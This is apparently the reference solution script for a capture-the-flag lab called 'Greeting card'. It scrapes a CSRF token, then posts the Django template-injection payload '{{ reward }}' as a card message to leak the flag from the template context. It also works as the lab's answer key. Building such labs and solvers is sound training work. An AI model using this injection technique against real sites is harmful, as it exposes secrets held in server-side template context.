#!/usr/bin/env python3
"""Reference exploit for lab 16 (Greeting card).

Usage: python solve.py http://127.0.0.1:<port>

The card message is compiled as a Django template, and the view passes the campaign reward code
(the flag) into that template's context as `reward`. Putting `{{ reward }}` in the message prints
it. Standard library only. Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )
    page = opener.open(f"{base}/", timeout=10).read().decode()
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)

    body = urllib.parse.urlencode({
        "csrfmiddlewaretoken": token,
        "recipient": "Alex",
        "message": "{{ reward }}",
    }).encode()
    rendered = opener.open(f"{base}/", data=body, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", rendered)
    if not match:
        sys.exit("no flag in the rendered card")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
